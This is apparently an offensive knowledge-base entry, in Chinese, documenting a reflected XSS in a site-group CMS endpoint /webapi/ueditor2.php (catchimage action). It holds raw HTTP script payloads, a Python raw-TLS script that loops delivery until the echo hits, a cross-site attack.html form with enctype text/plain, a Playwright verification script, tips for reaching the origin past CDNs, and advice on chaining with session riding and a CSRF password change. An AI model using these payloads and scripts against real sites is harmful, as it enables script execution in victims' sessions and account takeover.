# 站群 CMS /webapi/ueditor2.php — catchimage 请求体原样回显 → text/html 反射型 XSS

> 与同文件上的 SSRF 原语（本库 id=930，`source[]` 出站请求 oracle）是**两条独立结论**：
> 同一条 URL、同一个 action，一条走「请求体被回显」，一条走「参数被当 URL 抓取」。
> 打这个文件时两条都要试：SSRF 用它做内网探测，XSS 用它拿源内 JS 执行。

## 1. 前置条件

- 目标为 PHP 站群 / 企业站 CMS，存在 `/webapi/ueditor2.php`（**不是** `ueditor.php`，后者上传类动作有后台登录门）。
- 查询串必须带非空的 `s` 与 `t`：`?s=<任意站点码>&t=ueditor&action=catchimage`。
  `s` 实测接受任意串（本环境 `asdadqweg`），`t` 任意（惯例 `ueditor`）。
- 方法 POST，端点对 Content-Type 不敏感（表单/裸字节都行），但**要保留字面量 `<` 不被百分号编码**。
- 无需账号 / Cookie / Token；不校验 `Referer` / `Origin`；无 CSRF token。
- 直连源站：本机有代理时 `curl --noproxy '*'`；多 A 记录/CDN 时
  `--resolve <TARGET_HOST>:443:<ORIGIN_IP>` + `-H 'Host: <TARGET_HOST>'`。

## 2. 第一步：判定响应是否为「可执行文本」（单项即可定生死）

判据三件套，缺一即降级：

```http
POST /webapi/ueditor2.php?s=<SITE_CODE>&t=ueditor&action=catchimage HTTP/1.1
Host: <TARGET_HOST>
Content-Type: application/x-www-form-urlencoded
Content-Length: 45
Connection: close

<script>alert(document.domain)</script>QKXSS3
```

```http
HTTP/1.1 200 OK
Server: openresty
Content-Type: text/html; charset=utf-8          <-- ① 可执行 MIME
Transfer-Encoding: chunked
Set-Cookie: PHPSESSID=<REDACTED>; path=/; HttpOnly
                                               <-- ② 无 X-Content-Type-Options: nosniff
                                               <-- ③ 无 Content-Security-Policy

48
<script>alert(document.domain)</script>QKXSS3{"state":"ERROR","list":[]}
0
```

判定：
- `Content-Type: text/html` 且无 `nosniff`、无 CSP ⇒ 浏览器会把响应体当 HTML 解析并执行 `<script>`。
- chunk 头 `48`(hex)=72 字节 = body 45 + JSON 27(`{"state":"ERROR","list":[]}`)，
  证明**请求体原始字节与 JSON 在同一 chunk 内拼接**（同一次输出，不是跨请求串包）。

## 3. 第二步：回显是概率性的，必须重复投递

实测命中率：一轮 3/32（≈9%），前序 13/56（≈23%）。单发未回显**不能判否**。

用裸 TLS socket（避开 curl 的落盘/连接复用嫌疑），循环到命中：

```python
# probe.py  —— 循环投递直到在响应里看到未编码的 payload 前缀
import socket, ssl, re, sys

HOST = "<TARGET_HOST>"
IP   = "<ORIGIN_IP>"
PORT = 443
SITE = "<SITE_CODE>"
PATH = f"/webapi/ueditor2.php?s={SITE}&t=ueditor&action=catchimage"
BODY = b"<script>document.title='QKXSS_OK'</script>QKXSS3"
N    = 60

def once():
    req = (f"POST {PATH} HTTP/1.1\r\n"
           f"Host: {HOST}\r\n"
           f"Content-Type: application/x-www-form-urlencoded\r\n"
           f"Content-Length: {len(BODY)}\r\n"
           f"Connection: close\r\n\r\n").encode() + BODY
    ctx = ssl._create_unverified_context()
    with socket.create_connection((IP, PORT), timeout=10) as s:
        with ctx.wrap_socket(s, server_hostname=HOST) as ss:
            ss.sendall(req)
            data = b""
            while True:
                c = ss.recv(4096)
                if not c:
                    break
                data += c
    return data

for i in range(1, N + 1):
    r = once()
    hit = BODY[:24] in r                      # 关键：未编码的字面量字节
    print(i, "HIT" if hit else "-", len(r))
    if hit:
        sys.stdout.buffer.write(r)
        break
```

判据：出现 `<script>` 字面量（而不是 `%3Cscript%3E`）且伴随 chunk 长度 == len(body)+27。
命中即回显成立；N 建议 ≥30。

## 4. 第三步：浏览器验真（跨站表单触发，无需 token/Referer）

任意第三方域（实测用本地 `file://`，与真实第三方等价）放一个攻击页：

```html
<!-- attack.html -->
<form id="f" method="POST" enctype="text/plain"
      action="https://<TARGET_HOST>/webapi/ueditor2.php?s=<SITE_CODE>&t=ueditor&action=catchimage">
  <input name="x" value="<script>document.title='QKXSS_OK_7731';window.__qk=1</script>">
</form>
<script>f.submit()</script>
```

要点：
- `enctype="text/plain"` 是必须的 —— 默认的 `application/x-www-form-urlencoded` 会把 `<`/`>` 编码成 `%3C`/`%3E`，回显后不执行。
- 表单字段名随便（`x`），服务端忽略参数名，只回显整个 body。

Playwright 判定（重复导航直到命中，因为回显概率性）：

```python
from playwright.sync_api import sync_playwright

ATTACK = "file:///path/to/attack.html"
URL    = "https://<TARGET_HOST>/webapi/ueditor2.php?s=<SITE_CODE>&t=ueditor&action=catchimage"

with sync_playwright() as p:
    b  = p.chromium.launch()
    pg = b.new_page()
    ok = False
    for i in range(1, 31):
        pg.goto(ATTACK)                 # 每次重新提交表单
        try:
            pg.wait_for_load_state("load", timeout=10000)
        except Exception:
            pass
        if pg.url().startswith(URL):
            if pg.title() == "QKXSS_OK_7731":
                print("XSS EXEC at try", i, "title=", pg.title())
                ok = True
                break
        print(i, "no exec, url=", pg.url())
    print("RESULT", ok)
    b.close()
```

成立判据：`page.title()` 变成 payload 设置的值（实测第 4 次导航命中），或页面出现 `window.__qk === 1`。
命中前几次 body 只是 `{"state":"ERROR","list":[]}`，属正常。

## 5. 影响与真实边界（不要夸大）

- 成立：**目标源内任意 JS 执行**。攻击者页面能把脚本注入目标源，可读写目标源下的活体面（会员中心 `/account/*`、后台 `/admin/*` 等同源接口），可做 CSRF 链的前端部分。
- Cookie：`PHPSESSID` 带 `HttpOnly` ⇒ `document.cookie` 读不到会话，**不能直接窃取 cookie**。
- 会话骑乘：Cookie 无 `SameSite` 属性走默认 Lax ⇒ 跨站 POST 首跳不带 cookie；但脚本已在源内执行，随后的**同源** `fetch()` 会自动携带受害者会话。因此危害是「以受害者身份在源内发请求」，不是「拿到会话」。
- 概率性回显：真实利用需要让受害者页面用定时器 / 多 iframe 重投（例如 `setInterval` 连续重新提交表单 ~30 次）。
- 覆盖范围：仅 Host/节点同时满足「该 vhost 提供 `ueditor2.php`」的源；同站群的其他边缘节点/其他业务 vhost 可能 302 或 TLS reset，**不影响本判定，但也不要把结论平移到别的 Host**。

## 6. 常见失败原因（排查表）

| 现象 | 原因 / 处置 |
|---|---|
| 单发没看到回显，直接判否 | 回显概率 9%~23%，必须循环 ≥30 次 |
| 响应里是 `%3Cscript%3E` | body 被 URL 编码：浏览器端改 `enctype="text/plain"`，脚本端发裸字节 |
| 回显内容串到了上一个响应 | curl/长连接复用导致；加 `Connection: close` 或改用裸 TLS socket |
| 拿到 `{"state":"ERROR","list":[]}` 但没有前置 body | 本次未命中，继续投递（这就是那 77%~91%） |
| 浏览器打开一直是纯 JSON 文本 | 响应头是 `application/json` 或带 `nosniff`/CSP ⇒ 不可执行，本条不适用 |
| 14B `access deny!!!` / 114B 登录超时 | 打错文件：`ueditor.php` 有登录门，只有 `ueditor2.php` 无门 |
| 代理错误页 / CDN 首页 / 假 200 | 缺 `--noproxy '*'` 或没 `--resolve` 钉源站 |
| 302 / TLS reset | 该 Host 在这个节点不存在此文件；换回可用源站或换 Host，别当 XSS 不成立 |

## 7. 关联知识

- 同文件 SSRF（`catchimage` + `source[]` 出站 oracle、开放重定向绕过私网过滤）：本库 **id=930**。
- 同站群 `/webapi/ueditor.php` 的 config 未授权泄露（上传类动作有登录门）：本库 **id=874**。
- 同站群 `/webapi/kindupload.php` 未授权图片上传（可作备用 HTML 托管面）：本库 **id=838**。
- 同站群会员中心 `/account/settings.php` 改密不校验原密码、无 CSRF token（本条的会话骑乘可与之串链）：本库 **id=865**。